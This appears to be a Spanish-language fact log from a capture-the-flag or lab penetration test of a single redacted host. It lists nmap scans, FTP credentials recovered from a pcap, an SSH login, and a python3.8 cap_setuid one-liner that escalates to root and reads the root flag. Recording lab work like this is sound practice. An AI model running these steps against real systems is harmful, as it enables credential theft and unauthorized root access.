# FACTS

Inmutable. Se corrige con hecho nuevo, no editando.

| ID | tag | hecho | comando | artefacto | ts | padre |
| --- | --- | --- | --- | --- | --- | --- |
| F-001 | VERIFIED | target <target-ip> (case-01) y alcance definidos | — | TARGET.md | 2026-11-27T05:37:00Z | — |
| F-002 | VERIFIED | puertos TCP abiertos: 21/ftp, 22/ssh, 80/http | nmap -p- --min-rate 2000 -T4 -n -Pn -oN loot/nmap-alltcp.txt <target-ip> | loot/nmap-alltcp.txt | 2026-11-27T05:37:30Z | I-001 |
| F-003 | VERIFIED | servicios: 21/ftp vsftpd 3.0.3, 22/ssh OpenSSH 8.2p1 Ubuntu, 80/http Gunicorn 'Security Dashboard' | nmap -sV -sC -p21,22,80 <IP> | logs/2026-11-27.log | 2026-11-27 05:40 | I-002 |
| F-004 | VERIFIED | captura pcap expone credenciales FTP <redacted>:<redacted> | análisis de la captura descargada de /capture (loot/data-*.pcap) | loot/creds.txt, loot/data-*.pcap | 2026-11-27 | I-003 |
| F-005 | VERIFIED | SSH como <redacted> (uid=1001); user.txt <redacted-hex32> | ssh <redacted>@<IP>; id; cat user.txt | logs/2026-11-27.log | 2026-11-27 | I-004 |
| F-006 | VERIFIED | /usr/bin/python3.8 tiene cap_setuid → uid=0; root.txt <redacted-hex32> | python3.8 -c 'import os; os.setuid(0); os.system("id; cat /root/root.txt")' | logs/2026-11-27.log | 2026-11-27 | I-005 |
